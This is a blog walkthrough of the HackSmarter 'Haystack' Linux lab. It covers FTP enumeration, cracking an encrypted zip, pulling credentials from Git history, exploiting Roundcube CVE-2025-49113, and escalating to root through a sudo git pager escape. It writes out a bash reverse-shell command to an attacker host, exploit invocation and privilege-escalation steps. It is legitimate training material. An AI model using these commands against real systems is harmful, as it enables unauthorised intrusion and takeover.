---
layout: post
title: "HackSmarter: Haystack (Medium) - Walkthrough"
author: "Suraj Sharma"
date: 2026-12-01
categories: [walkthrough]
tags: [Linux, HackSmarter, OSCP+, CVE-2025-49113, Privilege Escalation]
image:
  path: /assets/img/headers/hacksmarter-haystack.png
  alt: HackSmarter Haystack
---

# About

Haystack is a Linux challenge lab from HackSmarter and is part of their OSCP-like collection. The machine is designed to test common OSCP skills, including network enumeration, credential discovery, source-code review, lateral movement, and privilege escalation.

The intended path does not rely on an unplanned kernel exploit. Instead, it rewards careful enumeration and following credentials across different services.

You can play the lab here: [HackSmarter Haystack](https://www.hacksmarter.org/courses/1574ceb8-4d9a-4177-8b4d-7a398e369552)

# Reconnaissance

I started by checking for live services with RustScan, then used Nmap for service and script enumeration.

```bash
rustscan -a 10.0.31.196 -- -sC -sV -oN nmap.txt
```

![RustScan results](/assets/img/posts/haystack/image-5.png)

The scan showed the following open ports:

```text
21/tcp   open  FTP       vsftpd 3.0.5
22/tcp   open  SSH       OpenSSH 10.2p1
80/tcp   open  HTTP      Apache 2.4.66
110/tcp  open  POP3      Dovecot
143/tcp  open  IMAP      Dovecot
993/tcp  open  IMAPS     Dovecot
995/tcp  open  POP3S     Dovecot
```

The host provides several likely entry points: anonymous FTP, a web application, SSH, and an exposed mail stack. I began with FTP because it exposed downloadable files without authentication.

## FTP Enumeration

Anonymous login was enabled.

```bash
ftp 10.0.31.196
```

The FTP directory contained a number of application and backup files:

```text
app.zip
backup.sh
blog.zip
joomla.sql
terraform.zip
```

I downloaded `app.zip` and checked its type.

```bash
ftp 10.0.31.196
cd /
get app.zip
exit

file app.zip
app.zip: Zip archive data, at least v5.1 to extract, compression method=AES Encrypted
```

The archive is encrypted, so the next step was to convert it into a format John the Ripper can process.

```bash
zip2john app.zip > app.hash
john --wordlist=/usr/share/wordlists/rockyou.txt app.hash
```

![Cracking the app.zip password](/assets/img/posts/haystack/image-6.png)

After obtaining the archive password, I extracted and enumerated the project.

```bash
7z x app.zip
cd app
ls -la
```

![Contents of the extracted application](/assets/img/posts/haystack/image-7.png)

## Source Code and Git Review

The extracted archive contained a React-style application along with its local environment file and Git repository.

The Git log showed two commits:

```text
f89b4ad - TODO: add a .gitignore
ee7e8b5 - initial commit
```

This is an important pattern to recognize. Even if a secret is removed from the latest commit, it may remain in Git history.

```bash
git log
git checkout ee7e8b5
```

I checked out the initial commit first and then removed the generated environment file after an overwrite conflict.

```bash
git checkout ee7e8b5
rm -rf .env.local
git checkout ee7e8b5
```

![Removing the tracked environment file before checking out an older commit](/assets/img/posts/haystack/image-10.png)

![Git history contains an older commit with secrets](/assets/img/posts/haystack/image-8.png)

After switching to the earlier commit, I inspected the environment file that had been tracked in the initial version.

```bash
cat .env.local
```

The file contained database credentials:

```text
# Environment variables required to connect the app with your Neo4j database
NEO4J_URI=10.0.0.1
NEO4J_USER=justin
NEO4J_PASSWORD=ArepasConQueso2026!
```

![Recovering credentials from the earlier Git commit](/assets/img/posts/haystack/image-9.png)

The `.gitignore` was added only in the newest commit, so the credential file was accidentally included in the initial commit and later remained in the repository history.

## Web and SSH Access

Directory enumaration, I found http://10.0.31.196/roundcube

```bash
➜  Haystack feroxbuster -u http://10.0.31.196/

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.0.31.196/
 🚩  In-Scope Url          │ 10.0.31.196
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        9l       32w      313c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       29w      316c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       29w      351c http://10.0.31.196/images => http://10.0.31.196/images/
200      GET       33l      165w     4474c http://10.0.31.196/js/smoothscroll.js
200      GET        6l       77w     3351c http://10.0.31.196/css/owl.carousel.min.css
200      GET      316l      650w    12888c http://10.0.31.196/index.html
200      GET        1l      281w    14239c http://10.0.31.196/js/aos.js
200      GET      254l     2027w   132041c http://10.0.31.196/images/project/project-image01.jpg
200      GET      292l     1302w   109333c http://10.0.31.196/images/female-avatar.png
200      GET      691l     1134w    13891c http://10.0.31.196/css/templatemo-digital-trend.css
200      GET        1l      218w    26053c http://10.0.31.196/css/aos.css
200      GET        4l       66w    31000c http://10.0.31.196/css/font-awesome.min.css
200      GET      285l     2713w   159411c http://10.0.31.196/images/project/project-image02.jpg
200      GET        2l     1283w    86927c http://10.0.31.196/js/jquery.min.js
200      GET        7l     1929w   153182c http://10.0.31.196/css/bootstrap.min.css
301      GET        9l       29w      347c http://10.0.31.196/js => http://10.0.31.196/js/
301      GET        9l       29w      348c http://10.0.31.196/css => http://10.0.31.196/css/
301      GET        9l       29w      350c http://10.0.31.196/fonts => http://10.0.31.196/fonts/
200      GET      189l      463w     7598c http://10.0.31.196/contact.html
200      GET      201l      491w     7846c http://10.0.31.196/project-detail.html
200      GET      223l      542w     9187c http://10.0.31.196/blog.html
200      GET       52l       67w      917c http://10.0.31.196/js/custom.js
200      GET      221l     1413w   110141c http://10.0.31.196/images/office.png
200      GET        7l      277w    44342c http://10.0.31.196/js/owl.carousel.min.js
200      GET      288l     1759w   139600c http://10.0.31.196/fonts/fontawesome-webfont.woff2
200      GET      293l     1783w   128638c http://10.0.31.196/images/working-girl.png
200      GET        7l      639w    55775c http://10.0.31.196/js/bootstrap.min.js
200      GET      561l     2857w   202110c http://10.0.31.196/images/project/project-image05.jpg
200      GET     2574l     4782w   258854c http://10.0.31.196/fonts/FontAwesome.otf
200      GET      392l     2209w   177523c http://10.0.31.196/fonts/fontawesome-webfont.woff
200      GET      415l     3187w   230800c http://10.0.31.196/images/project/project-image03.jpg
200      GET      330l     1300w    89747c http://10.0.31.196/images/project/project-detail/male-avatar.png
200      GET     1452l     5979w   212524c http://10.0.31.196/fonts/fontawesome-webfont.eot
200      GET      308l     2101w   161313c http://10.0.31.196/images/newsletter.png
200      GET      895l     4521w   377666c http://10.0.31.196/images/project/project-image04.jpg
200      GET        6l       44w     1013c http://10.0.31.196/css/owl.theme.default.min.css
200      GET      316l      650w    12888c http://10.0.31.196/
200      GET     1452l     5977w   212322c http://10.0.31.196/fonts/fontawesome-webfont.ttf
200      GET      865l     3767w   313705c http://10.0.31.196/images/project/project-detail/interview-process.jpg
200      GET        9l       56w     4428c http://10.0.31.196/js/rellax.min.js
200      GET      182l     1039w   100432c http://10.0.31.196/images/project/project-detail/personal-website.png
200      GET     2671l    62869w   444379c http://10.0.31.196/fonts/fontawesome-webfont.svg
200      GET      126l      860w    62267c http://10.0.31.196/images/blog/blog-sidebar-image02.jpg
200      GET      110l      853w    64670c http://10.0.31.196/images/blog/blog-sidebar-image01.jpg
200      GET      116l      788w    63043c http://10.0.31.196/images/blog/blog-sidebar-image.jpg
200      GET      675l     3638w   254812c http://10.0.31.196/images/blog/blog-header-image.jpg
301      GET        9l       29w      354c http://10.0.31.196/roundcube => http://10.0.31.196/roundcube/
301      GET        9l       29w      359c http://10.0.31.196/roundcube/logs => http://10.0.31.196/roundcube/logs/
301      GET        9l       29w      359c http://10.0.31.196/roundcube/temp => http://10.0.31.196/roundcube/temp/
301      GET        9l       29w      361c http://10.0.31.196/roundcube/config => http://10.0.31.196/roundcube/config/
200      GET       24l       43w      529c http://10.0.31.196/roundcube/bin/makedoc.sh
200      GET       51l      161w     1233c http://10.0.31.196/roundcube/bin/jsshrink.sh
200      GET       47l      169w     1964c http://10.0.31.196/roundcube/bin/initdb.sh
200      GET       37l      146w     1658c http://10.0.31.196/roundcube/bin/gc.sh
200      GET      117l      391w     3763c http://10.0.31.196/roundcube/bin/msgimport.sh
200      GET      117l      384w     3709c http://10.0.31.196/roundcube/bin/updatecss.sh
200      GET       39l      148w     1755c http://10.0.31.196/roundcube/bin/updatedb.sh
200      GET       65l      308w     2730c http://10.0.31.196/roundcube/bin/decrypt.sh
200      GET      149l      455w     4444c http://10.0.31.196/roundcube/bin/msgexport.sh
200      GET       31l      112w     1329c http://10.0.31.196/roundcube/bin/cleandb.sh
200      GET      148l      596w     6434c http://10.0.31.196/roundcube/bin/installto.sh
200      GET       68l      225w     2437c http://10.0.31.196/roundcube/bin/moduserprefs.sh
200      GET        0l        0w        0c http://10.0.31.196/roundcube/config/config.inc.php
200      GET        1l       25w      281c http://10.0.31.196/roundcube/logs/errors.log
200      GET      328l     1169w    13026c http://10.0.31.196/roundcube/bin/update.sh
200      GET        0l        0w        0c http://10.0.31.196/roundcube/config/mimetypes.php
301      GET        9l       29w      360c http://10.0.31.196/roundcube/skins => http://10.0.31.196/roundcube/skins/
200      GET       20l       44w      674c http://10.0.31.196/roundcube/skins/elastic/meta.json
200      GET        9l       52w     3495c http://10.0.31.196/roundcube/skins/elastic/thumbnail.png
200      GET      118l      666w     4969c http://10.0.31.196/roundcube/skins/elastic/README.md
200      GET       38l       90w      853c http://10.0.31.196/roundcube/skins/elastic/watermark.html
200      GET       13l      677w    61312c http://10.0.31.196/roundcube/skins/elastic/ui.min.js
200      GET     4379l    12750w   159301c http://10.0.31.196/roundcube/skins/elastic/ui.js
301      GET        9l       29w      358c http://10.0.31.196/roundcube/bin => http://10.0.31.196/roundcube/bin/
301      GET        9l       29w      362c http://10.0.31.196/roundcube/plugins => http://10.0.31.196/roundcube/plugins/
301      GET        9l       29w      366c http://10.0.31.196/roundcube/public_html => http://10.0.31.196/roundcube/public_html/
200      GET       24l       51w      610c http://10.0.31.196/roundcube/plugins/new_user_identity/composer.json
200      GET       24l       54w      640c http://10.0.31.196/roundcube/plugins/additional_message_headers/composer.json
200      GET       20l       95w      781c http://10.0.31.196/roundcube/plugins/krb_authentication/config.inc.php.dist
200      GET       24l       42w      573c http://10.0.31.196/roundcube/plugins/krb_authentication/composer.json
200      GET       15l       96w      646c http://10.0.31.196/roundcube/plugins/new_user_identity/config.inc.php.dist
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/new_user_identity/new_user_identity.php
200      GET       24l       77w      829c http://10.0.31.196/roundcube/plugins/identity_select/composer.json
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/identity_select/identity_select.php
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/jqueryui/jqueryui.php
200      GET       29l      108w     1040c http://10.0.31.196/roundcube/plugins/jqueryui/composer.json
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/additional_message_headers/additional_message_headers.php
200      GET       31l      234w     1546c http://10.0.31.196/roundcube/plugins/jqueryui/README
200      GET       24l       53w      631c http://10.0.31.196/roundcube/plugins/virtuser_query/composer.json
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/virtuser_query/virtuser_query.php
200      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/identicon/identicon_engine.php
200      GET       10l       38w      293c http://10.0.31.196/roundcube/plugins/jqueryui/config.inc.php.dist
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/attachment_reminder/attachment_reminder.php
200      GET       25l       49w      633c http://10.0.31.196/roundcube/plugins/identicon/composer.json
200      GET       24l       51w      625c http://10.0.31.196/roundcube/plugins/squirrelmail_usercopy/composer.json
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/identicon/identicon.php
200      GET       28l      118w     1088c http://10.0.31.196/roundcube/plugins/squirrelmail_usercopy/config.inc.php.dist
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/squirrelmail_usercopy/squirrelmail_usercopy.php
200      GET       17l      121w     1978c http://10.0.31.196/roundcube/plugins/attachment_reminder/attachment_reminder.min.js
200      GET       29l       72w      779c http://10.0.31.196/roundcube/plugins/attachment_reminder/composer.json
200      GET       17l      125w     7106c http://10.0.31.196/roundcube/plugins/acl/acl.min.js
200      GET       87l      262w     2498c http://10.0.31.196/roundcube/plugins/attachment_reminder/attachment_reminder.js
200      GET       24l       58w      666c http://10.0.31.196/roundcube/plugins/password/composer.json
200      GET       24l       47w      589c http://10.0.31.196/roundcube/plugins/acl/composer.json
200      GET       17l      107w     1418c http://10.0.31.196/roundcube/plugins/password/password.min.js
200      GET       33l      197w     1371c http://10.0.31.196/roundcube/plugins/acl/config.inc.php.dist
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/acl/acl.php
200      GET        1l       13w    36798c http://10.0.31.196/roundcube/plugins/newmail_notifier/favicon.ico
200      GET       62l      221w     2265c http://10.0.31.196/roundcube/plugins/password/password.js
200      GET        5l       12w     1928c http://10.0.31.196/roundcube/plugins/newmail_notifier/overlay.ico
200      GET       24l       70w      735c http://10.0.31.196/roundcube/plugins/newmail_notifier/composer.json
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/password/password.php
500      GET        0l        0w        0c http://10.0.31.196/roundcube/plugins/newmail_notifier/newmail_notifier.php
200      GET       26l      104w     1335c http://10.0.31.196/roundcube/bin/indexcontacts.sh
200      GET      141l      473w     4740c http://10.0.31.196/roundcube/bin/deluser.sh
```

![Feroxbuster discovers the Roundcube installation](/assets/img/posts/haystack/image-17.png)

I tested the discovered password against the web login and it worked.

```text
Username: justin
Password: ArepasConQueso2026!
```

![Roundcube login page](/assets/img/posts/haystack/image-13.png)

![Authenticated Roundcube session](/assets/img/posts/haystack/image-14.png)

On the about modal, it revealed the roundcube version, which was affected by CVE-2025-49113:

CVE-2025-49113 is a critical post-authentication remote code execution (RCE) vulnerability in Roundcube Webmail caused by PHP object deserialization

![Roundcube version information](/assets/img/posts/haystack/image-15.png)

![Roundcube exploit output](/assets/img/posts/haystack/image-16.png)

Clone the repo and run the exploit:

```bash
git clone https://github.com/hakaioffsec/CVE-2025-49113-exploit.git

php exploit.php http://10.0.31.196/roundcube justin ArepasConQueso2026! "bash -c 'bash -i >& /dev/tcp/10.200.127.169/4444 0>&1'"
[+] Starting exploit (CVE-2025-49113)...
[*] Checking Roundcube version...
[*] Detected Roundcube version: 10610
[+] Target is vulnerable!
[+] Login successful!
[*] Exploiting...
```


```bash
➜  Haystack penelope -p 4444
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.23.130 • 172.18.0.1 • 172.17.0.1 • 10.200.127.169
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => lk-linux2 10.0.31.196 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/kali/.penelope/sessions/lk-linux2~10.0.31.196-Linux-x86_64/2026_12_02-03_45_44-844-www-data(33).log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@lk-linux2:/$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
We successfully got shell access as www!

There was no useful `sudo` path from this account, but enumerating `/home` revealed two local users:

```bash
www-data@lk-linux2:/home$ ls -la
drwxr-x--- 3 gilbert gilbert 4096
drwxr-xr-- 6 justin  justin 4096
```

Because the database credentials belonged to Justin, I tested password reuse locally with `su`.

```bash
su justin
Password: ArepasConQueso2026!

id
uid=1000(justin) gid=1000(justin) groups=1000(justin),4(adm),100(users)
```

This successfully moved the shell from `www-data` to `justin`.

# User Access

While continuing enumeration as Justin, I found the password for the next user, Gilbert:

```text
gilbert password: 1xXOneMoreCachapaXx1
```

I used SSH to switch to Gilbert directly.

```bash
ssh gilbert@10.0.31.196
```

After authenticating, the session was confirmed as Gilbert:

```text
gilbert@lk-linux2:~$
```

# Privilege Escalation

The next step was to inspect Gilbert's sudo permissions.

```bash
sudo -l
```

The output showed that Gilbert could run a single command as root:

```bash
User gilbert may run the following commands on lk-linux2:
    (root) /usr/bin/git diff *
```

At first glance, `/usr/bin/git diff *` appears to allow only a read-only diff. However, Git can start an external pager, and if the pager is interactive, it can provide shell escape options. It may be possible to invoke this behavior through the less pager.

I ran the allowed command and used the less pager escape.

```bash
sudo /usr/bin/git diff /etc/passwd
```

The diff output was displayed through the pager. At the `less` prompt, typing `!bash` requested a shell command through the pager:

```text
!bash
root@lk-linux2:/home/gilbert#
```

The shell prompt changed to `root`, and the identity was verified:

```bash
id
uid=0(root) gid=0(root) groups=0(root)

cd /root
ls
root.txt
```

This completed the privilege escalation from Gilbert to root.

# Lessons Learned

- FTP directories should not allow anonymous access to sensitive backups or source archives.
- ZIP passwords and application secrets do not provide strong protection if a wordlist can recover them.
- Secrets must be revoked and rotated when they are committed to Git, because deleting a file in a new commit does not remove it from history.
- `.env` files and local configuration files should never be stored in public repositories or downloadable backups.
- Password reuse should be prevented across database, web, SSH, and local accounts.
- Sudo rules should use the exact command arguments required for administration. Allowing a broad Git subcommand can expose pager and editor escapes.
- Privileged tools that launch external programs should be carefully sandboxed or restricted in `sudoers`.

Signing out.
